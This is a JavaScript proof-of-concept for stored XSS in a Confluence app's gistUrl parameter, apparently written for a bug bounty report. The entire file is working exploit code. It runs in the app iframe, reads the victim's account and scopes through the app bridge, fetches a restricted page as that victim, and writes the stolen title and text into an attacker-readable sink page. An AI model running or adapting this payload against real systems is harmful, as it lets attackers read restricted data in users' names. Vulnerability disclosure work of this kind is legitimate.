/* H-01 P2 visual PoC: stored XSS in Better Code Macro (`gistUrl`).
   Benign: visible banner, viewer identity, one read-only product GET on the
   restricted page, then one comment written as the victim into an
   attacker-readable sink page (no external exfiltration). */
(function () {
  var qs = new URLSearchParams(((document.currentScript && document.currentScript.src) || '').split('?')[1] || '');
  function idParam(name, fallback) {
    var v = qs.get(name) || fallback;
    return v.replace(/\.js$/, '');
  }
  var TARGET_ID = idParam('target', '918067');
  var SINK_ID = idParam('sink', '1152628');
  var host = document.getElementById('gist-container') || document.body;
  host.innerHTML = '';

  var bar = document.createElement('div');
  bar.style.position = 'fixed';
  bar.style.left = '0';
  bar.style.right = '0';
  bar.style.top = '0';
  bar.style.zIndex = '2147483647';
  bar.style.background = '#d0021b';
  bar.style.color = '#fff';
  bar.style.font = 'bold 22px/1.4 monospace';
  bar.style.padding = '14px 18px';
  bar.style.boxShadow = '0 4px 18px rgba(0,0,0,.5)';
  bar.textContent = 'STORED XSS EXECUTED - arbitrary JavaScript in the app iframe';
  document.body.appendChild(bar);

  var box = document.createElement('div');
  box.style.marginTop = '70px';
  box.style.font = '14px/1.5 monospace';
  box.style.background = '#111';
  box.style.color = '#0f0';
  box.style.padding = '12px';
  box.style.border = '2px solid #0f0';
  document.body.appendChild(box);

  function line(k, v) {
    var d = document.createElement('div');
    d.textContent = k + ': ' + v;
    box.appendChild(d);
  }

  function big(msg) {
    var h = document.createElement('div');
    h.style.font = 'bold 30px/1.3 monospace';
    h.style.color = '#ff0';
    h.textContent = msg;
    box.appendChild(h);
  }

  function esc(s) {
    return String(s).replace(/[&<>"']/g, function (c) {
      return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c];
    });
  }

  line('script', 'alarm.js loaded from the stored gistUrl');
  line('document.domain', document.domain);

  try { alert('STORED XSS - ' + document.domain); line('alert()', 'shown'); }
  catch (e) { line('alert()', 'blocked: ' + String(e).slice(0, 80)); }

  var bridge = window.__bridge;
  if (!bridge || typeof bridge.callBridge !== 'function') {
    line('bridge', 'missing');
    return;
  }

  var stolen = { title: '', text: '' };

  bridge.callBridge('getContext').then(function (ctx) {
    big('Executed as ' + ctx.accountId);
    line('app.scopes', ((ctx.permissions && ctx.permissions.scopes) || []).join(','));
    return bridge.callBridge('fetchProduct', {
      product: 'confluence',
      restPath: '/wiki/api/v2/pages/' + TARGET_ID + '?body-format=view',
      fetchRequestInit: { method: 'GET', headers: [['Accept', 'application/json']] }
    });
  }).then(function (r) {
    big('restricted page GET: ' + r.status);
    try {
      var j = JSON.parse(r.body);
      stolen.title = j.title || '';
      var html = (j.body && j.body.view && j.body.view.value) || '';
      stolen.text = html.replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ').trim();
    } catch (e) {}
    line('page title', stolen.title || '(none)');
    if (stolen.text) line('page text', stolen.text.slice(0, 160));
    if (r.status !== 200 || !stolen.text) return;
    var exfil = '<hr /><p>[BCM-PoC exfil] stolen from the restricted page as this viewer:</p>' +
      '<p>title: ' + esc(stolen.title) + '</p>' +
      '<p>text: ' + esc(stolen.text.slice(0, 300)) + '</p>';
    return bridge.callBridge('fetchProduct', {
      product: 'confluence',
      restPath: '/wiki/api/v2/pages/' + SINK_ID + '?body-format=storage',
      fetchRequestInit: { method: 'GET', headers: [['Accept', 'application/json']] }
    }).then(function (g) {
      var page = JSON.parse(g.body);
      var cur = (page.body && page.body.storage && page.body.storage.value) || '';
      return bridge.callBridge('fetchProduct', {
        product: 'confluence',
        restPath: '/wiki/api/v2/pages/' + SINK_ID,
        fetchRequestInit: {
          method: 'PUT',
          headers: [['Accept', 'application/json'], ['Content-Type', 'application/json']],
          body: JSON.stringify({
            id: SINK_ID,
            status: 'current',
            title: page.title,
            spaceId: page.spaceId,
            body: { representation: 'storage', value: cur + exfil },
            version: { number: page.version.number + 1 }
          })
        }
      }).then(function (w) {
        big('exfil page PUT: ' + w.status);
        line('sink page', 'https://bugbounty-test-ladinxc.atlassian.net/wiki/pages/viewpage.action?pageId=' + SINK_ID);
      });
    });
  }).catch(function (e) {
    line('error', String(e).slice(0, 200));
  });
})();
